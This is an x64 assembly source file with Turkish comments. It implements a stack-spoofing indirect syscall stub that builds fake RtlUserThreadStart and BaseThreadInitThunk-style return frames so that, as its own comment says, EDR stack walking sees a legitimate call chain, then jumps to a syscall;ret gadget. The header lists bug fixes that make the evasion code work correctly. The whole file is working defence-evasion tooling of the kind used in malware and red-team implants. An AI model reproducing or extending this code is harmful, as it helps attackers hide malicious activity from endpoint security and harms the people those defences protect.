; ============================================================
;  SpoofStub.asm - Stack spoofing syscall stub (DUZELTILMIS)
;  NTSTATUS DoSpoofedSyscall(ssn, gadget, a1..a11)
;
;  DUZELTME 1 (takilma): eski kod [rbx]'e yanlis adres yazip
;    'jmp [rbx]'i kendi uzerine donduruyordu -> SONSUZ DONGU.
;    Artik gadget'in 'ret'i dogrudan SpoofCleanup'a doner.
;  DUZELTME 2 (yanlis SSN): 'mov eax,ecx' ile SSN ayarlandiktan
;    sonra sahte cerceve yazimi ve 'lea rax,...' RAX'i (dolayisiyla
;    EAX=SSN'i) eziyordu -> syscall COP SSN ile calisiyordu.
;    Simdi SSN saklanip 'jmp'ten HEMEN once eax'e yukleniyor.
;  DUZELTME 3: non-volatile RBX/RSI saklanip geri yukleniyor ve
;    cleanup 'ret' ile dengeli donuyor.
; ============================================================

EXTERN g_SpoofBTIT:QWORD
EXTERN g_SpoofRUTS:QWORD
EXTERN g_SpoofJmpRbx:QWORD
EXTERN g_SpoofGadget:QWORD

.data
    g_SavedRsp      dq 0
    g_SavedRetAddr  dq 0
    g_SavedRbx      dq 0
    g_SavedRsi      dq 0
    g_SavedSsn      dq 0

.code

DoSpoofedSyscall PROC FRAME
    .endprolog

    ; --- Orijinal baglami sakla ---
    mov     qword ptr [g_SavedRsp], rsp
    mov     rax, qword ptr [rsp]
    mov     qword ptr [g_SavedRetAddr], rax
    mov     qword ptr [g_SavedRbx], rbx
    mov     qword ptr [g_SavedRsi], rsi

    ; --- SSN'i sakla (ecx hala ssn) ve gadget'i al ---
    mov     dword ptr [g_SavedSsn], ecx
    mov     r11, rdx                        ; r11 = syscall;ret gadget

    ; --- Sahte yigin icin yer ac ---
    sub     rsp, 100h

    ; --- Sahte cerceveler (EDR yigin yurumesinde gorunur) ---
    mov     rax, qword ptr [g_SpoofRUTS]
    add     rax, 21h
    mov     qword ptr [rsp+0A0h], rax
    mov     rax, qword ptr [g_SpoofBTIT]
    add     rax, 14h
    mov     qword ptr [rsp+70h], rax

    ; --- Syscall argumanlari ---
    mov     r10, r8                         ; a1 -> R10
    mov     rdx, r9                         ; a2 -> RDX
    mov     rcx, qword ptr [g_SavedRsp]
    mov     r8,  qword ptr [rcx+28h]        ; a3 -> R8
    mov     r9,  qword ptr [rcx+30h]        ; a4 -> R9

    mov     rsi, qword ptr [rcx+38h]
    mov     qword ptr [rsp+28h], rsi        ; a5
    mov     rsi, qword ptr [rcx+40h]
    mov     qword ptr [rsp+30h], rsi        ; a6
    mov     rsi, qword ptr [rcx+48h]
    mov     qword ptr [rsp+38h], rsi        ; a7
    mov     rsi, qword ptr [rcx+50h]
    mov     qword ptr [rsp+40h], rsi        ; a8
    mov     rsi, qword ptr [rcx+58h]
    mov     qword ptr [rsp+48h], rsi        ; a9
    mov     rsi, qword ptr [rcx+60h]
    mov     qword ptr [rsp+50h], rsi        ; a10
    mov     rsi, qword ptr [rcx+68h]
    mov     qword ptr [rsp+58h], rsi        ; a11

    ; --- gadget'in 'ret'i SpoofCleanup'a donsun ---
    lea     rax, SpoofCleanup
    mov     qword ptr [rsp], rax

    ; --- SSN'i EN SON yukle (yukaridaki rax islemleri ezmisti) ---
    mov     eax, dword ptr [g_SavedSsn]

    ; --- syscall;ret gadget'ina atla ---
    jmp     r11

DoSpoofedSyscall ENDP

; ============================================================
;  SpoofCleanup - gadget'in 'ret'i buraya doner. RAX = NTSTATUS.
; ============================================================
SpoofCleanup PROC
    mov     rsp, qword ptr [g_SavedRsp]
    mov     rbx, qword ptr [g_SavedRbx]
    mov     rsi, qword ptr [g_SavedRsi]
    ret
SpoofCleanup ENDP

END
